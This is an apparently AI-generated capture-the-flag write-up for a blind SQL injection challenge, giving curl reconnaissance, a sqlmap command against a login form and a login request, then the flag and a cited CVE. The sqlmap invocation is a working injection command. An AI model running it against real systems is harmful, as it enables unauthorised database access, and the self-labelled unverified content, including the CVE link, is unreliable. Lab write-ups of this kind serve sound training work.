# Writeup: Blind SQLi

> Generado automáticamente por IA — verificar antes de usar

## Vector de Ataque

Blind SQL injection via the login form.

## Herramientas Necesarias

- `sqlmap`
- `curl`

## Pasos

### Reconnaissance

Identify the login form and the potential SQL injection vulnerability.

```bash
curl http://target:80/
```

### Exploitation

Use sqlmap to extract the password from the database.

```bash
sqlmap -u http://target:80/ --data="username=admin&password=payload" --batch --dbms=sqlite
```

### Flag_capture

Use the extracted password to log in and capture the flag.

```bash
curl -X POST -d "username=admin&password=extracted_password" http://target:80/
```

## CVEs Relacionados

- CVE-2022-23818

## Flag

`CTF{Bl1nd_SQl_1nj3ct10n}`

## Writeup Detallado

# Writeup: Blind SQLi
## Introduction
This challenge involves a blind SQL injection vulnerability in a web application. The goal is to extract the admin's password from the database and use it to log in and capture the flag.
## Reconnaissance
The first step is to identify the login form and the potential SQL injection vulnerability. We can do this by sending a GET request to the target URL and analyzing the response.
```bash
curl http://target:80/
```
## Exploitation
Once we have identified the potential vulnerability, we can use sqlmap to extract the password from the database. We will use the `--data` option to specify the login form data and the `--batch` option to run sqlmap in batch mode.
```bash
sqlmap -u http://target:80/ --data="username=admin&password=payload" --batch --dbms=sqlite
```
## Flag Capture
After extracting the password, we can use it to log in and capture the flag. We will send a POST request to the target URL with the extracted password.
```bash
curl -X POST -d "username=admin&password=extracted_password" http://target:80/
```
By following these steps, we can successfully exploit the blind SQL injection vulnerability and capture the flag.
